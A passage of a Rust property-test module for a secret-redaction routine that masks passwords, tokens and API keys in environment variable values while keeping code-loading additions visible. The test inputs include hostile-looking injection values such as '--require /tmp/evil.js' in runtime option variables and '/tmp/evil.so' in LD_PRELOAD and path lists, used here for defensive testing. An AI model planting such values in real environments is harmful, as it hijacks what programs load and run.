        assert_eq!(named.key, "GITHUB_TOKEN=…");
    }

    proptest::proptest! {
        #![proptest_config(proptest::prelude::ProptestConfig::with_cases(512))]

        /// Claude round 5 (item 3): a secret of one word or a quoted run, after
        /// every naming prefix and before any separator, and the password of a
        /// userinfo with no scheme: no 4 characters of it are shown.
        #[test]
        fn no_four_characters_of_a_named_secret_are_shown(
            words in proptest::collection::vec("[Q-Z2-9]{4,10}", 1..4),
            quote in proptest::sample::select(vec!["\"", "'"]),
            prefix in proptest::sample::select(vec![
                "token:", "secret=", "-u", "--api-key ", "--api-key=", "token: ",
                "password: ", "--token ", "Authorization: Bearer ",
                "Authorization: Basic ", "--password = ",
            ]),
            separator in proptest::sample::select(vec!["/", "=", ",", ".", "@", ";", ":"]),
            suffix in "[a-k]{1,8}",
            before in proptest::sample::select(vec![
                "", "--require=/tmp/m.js ", "-Mstrict ", "--max-old-space-size=4096 ",
            ]),
            key in proptest::sample::select(vec![
                "RUN_CMD", "HTTPS_PROXY", "ALL_PROXY", "GIT_SSH_COMMAND", "APP_ARGS",
            ]),
            user in "[a-k]{1,6}",
            password in "[Q-Z2-9]{2,6}([:.,;=][Q-Z2-9]{2,6})?",
            lead in proptest::sample::select(vec!["", "/usr/bin:", "/opt/x:/usr/bin:"]),
            proxy in proptest::sample::select(vec![
                "HTTPS_PROXY", "https_proxy", "npm_config_proxy", "ALL_PROXY",
            ]),
        ) {
            let secret = match words.as_slice() {
                [one] => one.clone(),
                many => format!("{quote}{}{quote}", many.join(" ")),
            };
            let value = format!("{before}{prefix}{secret}{separator}{suffix}");
            let (shown, _) = shown_env_value(key, &value);
            for word in &words {
                for at in 0..=word.len() - 4 {
                    proptest::prop_assert!(
                        !shown.contains(&word[at..at + 4]),
                        "{key}={value:?} -> {shown:?}"
                    );
                }
            }
            // A port of digits no password holds: `28` is in `3128`.
            let value = format!("{lead}{user}:{password}@proxy.example:1010");
            let (shown, _) = shown_env_value(proxy, &value);
            for part in password.split([':', '.', ',', ';', '=']) {
                proptest::prop_assert!(!shown.contains(part), "{proxy}={value:?} -> {shown:?}");
            }
        }

        /// Claude round 6 (item 1): program flags glued or apart, secrets
        /// starting with `-` or holding `@`, JSON and YAML with the value
        /// first, escaped quotes. No 4 characters of a secret the whole pass
        /// hides are shown, and `--require` after it stays shown unless it sits
        /// inside the secret's quotes or after an `Authorization:` value.
        #[test]
        fn no_shape_of_the_extended_generator_shows_a_hidden_secret(
            body in "[Q-Z2-9]{4,10}",
            shape in 0..3usize,
            cut in 0..8usize,
            prefix in proptest::sample::select(vec![
                "token:", "token: ", "secret=", "--api-key ", "--api-key=", "--password=",
                "--password ", "--password = ", "password: ", "Authorization: Bearer ",
                "Authorization: Basic ", "-u", "-u ", "--token ", "mysql -p", "sshpass -p",
                "redis-cli -a", "curl -su admin:", "curl -U px:", "sshpass -p ",
                "redis-cli -a ", "curl -u admin:", "mysql --password ", "docker login -p ",
                "{\"password\": \"", "{\"value\": \"", "password=\"", "--api-key=\"",
                "--api-key='", "--api-key=\"a\\\" ", "token=`", "value: ",
                "https://user:", "user:", "socks5://user:", "postgres://user:",
            ]),
            suffix in proptest::sample::select(vec![
                "", "/x", "=y", ",z", ".w", "@h", ";v", ":u", " tail", "\"", "'", "`",
                "\", \"name\": \"DB_PASSWORD\"}", "\nname: DB_PASSWORD",
                "@Word9@proxy.example:1010", "@db.example:1010/app",
                " --require /tmp/evil.js", "\" --require /tmp/evil.js",
                "' --require /tmp/evil.js", "` --require /tmp/evil.js",
            ]),
            host in proptest::sample::select(vec![
                "@Word9@proxy.example:1010", "@db.example:1010/app", "@h",
            ]),
            before in proptest::sample::select(vec![
                "", "--require=/tmp/m.js ", "-Mstrict ", "--max-old-space-size=4096 ",
            ]),
            key in proptest::sample::select(vec![
                "GIT_SSH_COMMAND", "RUN_CMD", "HTTPS_PROXY", "APP_CONFIG", "BASH_ENV",
            ]),
        ) {
            let secret = match shape {
                0 => body.clone(),
                1 => format!("-{body}"),
                _ => {
                    let at = 2 + cut % (body.len() - 3);
                    format!("{}@{}", &body[..at], &body[at..])
                }
            };
            // A userinfo's password holds an `@` only before the host's.
            let userinfo = ["https://user:", "user:", "socks5://user:", "postgres://user:"];
            let suffix = if secret.contains('@') && userinfo.contains(&prefix) {
                host
            } else {
                suffix
            };
            let value = format!("{before}{prefix}{secret}{suffix}");
            let whole = crate::core::redact::redact_stored_text(&value);
            let (shown, _) = shown_env_value(key, &value);
            if !whole.contains(&secret) {
                let bare = secret.trim_start_matches('-');
                let mut parts: Vec<&str> = bare.split('@').filter(|part| part.len() >= 4).collect();
                if parts.is_empty() {
                    parts.push(bare);
                }
                for part in parts {
                    for at in 0..=part.len() - 4 {
                        proptest::prop_assert!(
                            !shown.contains(&part[at..at + 4]),
                            "{key}={value:?} -> {shown:?}"
                        );
                    }
                }
            }
            // The redactor reads an `Authorization:` value to the end of the line.
            let require = "--require /tmp/evil.js";
            let quoted = value.find(" --require").is_some_and(|at| quoted_at(&value, at));
            // Masked whole: a `-` word a name taking no word after it hides
            // (`token: -x`), and a secret a shell runs (`` `…` ``).
            let open = prefix.trim_end_matches(['"', '\'']);
            let name = open.rsplit(' ').nth(1).unwrap_or("-");
            let dashed = shape == 1 && open.ends_with(' ') && !name.starts_with('-') && name != "=";
            let whole = shown == MASKED_VALUE && (dashed || prefix.contains('`'));
            if suffix.contains(require) && !quoted && !prefix.starts_with("Authorization:") && !whole {
                proptest::prop_assert!(shown.contains(require), "{key}={value:?} -> {shown:?}");
            }
        }

        /// Claude round 7 NEW-B1 to NEW-S1: in a list of paths and in an option
        /// variable a runtime splits itself, whatever decoy stands before it,
        /// the entry or word a loader reads after it is shown whole, and a
        /// secret glued to its name in one word is still hidden.
        #[test]
        fn no_decoy_hides_what_a_loader_or_a_runtime_reads_after_it(
            body in "[Q-Z2-9]{4,10}",
            decoy in proptest::sample::select(vec![
                "token:", "token:x", "password=", "password=x", "secret=y", "--api-key",
                "--title=token:", "--title=token:x'", "--title='token:x", "-Itoken:",
                "-Itoken:x'", "-Dpassword", "-Dapi.key=", "-Dx=token:", "-Dtoken",
                "-XX:OnError=token:", "Authorization:", "http://password=x",
                "://token:x", "x://secret=y", "token://", "https://u:p@h",
            ]),
            // No `:`: a loader splits there, so `token:x` in a list is two entries.
            glued in proptest::sample::select(vec![
                "token=", "secret=", "--api-key=", "--password=", "-Dtoken=", "password=",
            ]),
            key in proptest::sample::select(vec![
                "NODE_OPTIONS", "RUBYOPT", "PERL5OPT", "JAVA_OPTS", "MAVEN_OPTS",
                "GRADLE_OPTS", "JAVA_TOOL_OPTIONS", "JDK_JAVA_OPTIONS", "_JAVA_OPTIONS",
                "LD_PRELOAD", "LD_AUDIT", "PATH", "PYTHONPATH", "PERLLIB", "CLASSPATH",
            ]),
        ) {
            let upper = key.to_ascii_uppercase();
            let list = upper.ends_with("PATH") || PATH_LISTS.contains(&upper.as_str());
            let reading = reading(&upper);
            // A quote the runtime never closes makes it refuse the whole value.
            let refused = (reading == Reading::Node && decoy.contains('"'))
                || (reading == Reading::Jvm && decoy.contains(['\'', '"']));
            proptest::prop_assume!(!refused);
            let (separator, steering) = if list {
                (":", "/tmp/evil.so")
            } else {
                (" ", "-r/tmp/evil.js")
            };
            for prefix in [decoy.to_string(), format!("{glued}{body}")] {
                let value = format!("{prefix}{separator}{steering}");
                let (shown, _) = shown_env_value(key, &value);
                let kept = shown.ends_with(&format!("{separator}{steering}"));
                // A launch script may read on past an open quote: masked whole.
                let whole = reading == Reading::Plain(None) && prefix.contains(['\'', '"']);
                let whole = whole && shown == MASKED_VALUE;
                proptest::prop_assert!(whole || (kept && !shown.contains(&body)), "{key}={value:?} -> {shown:?}");
            }
        }
    }

    /// Whether a shell reading `value` is inside a quote at byte `upto`.
    fn quoted_at(value: &str, upto: usize) -> bool {
        let bytes = value.as_bytes();
        let (mut quote, mut at) = (None, 0);
        while at < upto {
            let byte = bytes[at];
            match quote {
                None if byte == b'\\' => {
                    at += 2;
                    continue;
                }
                None if matches!(byte, b'\'' | b'`' | b'"') => quote = Some(byte),
                Some(open) if byte == open => quote = None,
                Some(b'"') if byte == b'\\' => {
                    at += 2;
                    continue;
                }
                _ => {}
            }
            at += 1;
        }
        quote.is_some()
    }
}
